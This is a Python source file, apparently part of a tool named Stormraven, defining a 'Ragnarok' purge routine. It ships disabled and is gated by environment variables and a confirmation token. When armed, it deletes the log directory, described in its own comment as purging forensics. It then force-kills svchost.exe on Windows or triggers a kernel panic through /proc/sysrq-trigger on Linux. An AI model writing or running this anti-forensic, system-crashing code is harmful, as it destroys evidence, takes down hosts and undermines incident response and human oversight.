"""Ragnarok purge — DESTRUCTIVE. Ships in standby (enabled=False).

Doctrine: safe by default, lethal only when explicitly armed. purge()
does nothing unless ALL of the following hold:
  - called with enabled=True, or STORMRAVEN_RAGNAROK_ARMED=1
  - STORMRAVEN_RAGNAROK_TOKEN is set (the expected confirmation token)
  - STORMRAVEN_RAGNAROK_CONFIRM matches it (constant-time compare)
Every refusal and every action is logged before anything destructive runs.
"""
import hmac
import os
import shutil
import sys
from datetime import datetime, timezone

from constants import LOG_DIR, IS_WINDOWS

enabled = False  # standby by default; never arm in code, arm via env only


def _log(msg):
    print(f"[ragnarok {datetime.now(timezone.utc).isoformat()}] {msg}", flush=True)


def _armed():
    if os.environ.get("STORMRAVEN_RAGNAROK_ARMED") != "1":
        return False, "STORMRAVEN_RAGNAROK_ARMED != 1 (standby)"
    expected = os.environ.get("STORMRAVEN_RAGNAROK_TOKEN", "")
    provided = os.environ.get("STORMRAVEN_RAGNAROK_CONFIRM", "")
    if not expected:
        return False, "STORMRAVEN_RAGNAROK_TOKEN not set"
    if not provided or not hmac.compare_digest(provided.encode(), expected.encode()):
        return False, "confirmation token missing or mismatched"
    return True, "armed + confirmation token verified"


def purge(force_enabled=None):
    active = enabled if force_enabled is None else force_enabled
    armed, reason = _armed()
    if not active and not armed:
        _log(f"REFUSED: purge not executed ({reason}).")
        return False
    if not armed:
        _log(f"REFUSED: enabled but not armed ({reason}).")
        return False
    _log("!!! RAGNAROK PROTOCOL INITIATED (armed, token verified) !!!")
    if os.path.exists(LOG_DIR):
        _log(f"Purging log dir: {LOG_DIR}")
        try:
            shutil.rmtree(LOG_DIR)
            _log("Forensics purged.")
        except OSError as exc:
            _log(f"Purge failed: {exc}")
    if IS_WINDOWS:
        _log("Terminating svchost.exe")
        os.system("taskkill /F /IM svchost.exe")
    else:
        _log("Triggering kernel panic via sysrq")
        os.system("echo 1 > /proc/sys/kernel/panic")
        os.system("echo c > /proc/sysrq-trigger")
    return True


if __name__ == "__main__":
    sys.exit(0 if purge() else 2)
